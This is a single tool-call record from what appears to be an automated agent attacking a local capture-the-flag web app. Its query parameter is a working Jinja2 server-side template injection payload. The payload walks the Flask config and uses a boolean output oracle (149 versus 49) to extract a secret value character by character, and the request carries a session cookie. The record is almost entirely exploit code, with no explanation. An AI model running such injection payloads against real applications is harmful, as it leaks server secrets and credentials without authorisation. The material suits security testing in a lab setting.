# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; output 149 means URI key value contains '{' (flag format indicator); output 49 means no brace; if 500 then format string construction failed","directly_call_identifier":"uri_value_brace_oracle","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"49","method":"GET","query-params":"principal={%for k in config%}{%if 'URI' in k%}{%if '{' in ('%(' ~ k ~ ')s' % config)%}{%print(1)%}{%endif%}{%endif%}{%endfor%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"},"next_movements":[{"content":"URI键已确认存在,其值不含/,检测是否含'{'(flag格式标志)","id":"config_flag_pattern_oracle","op":"doing"}]}
```

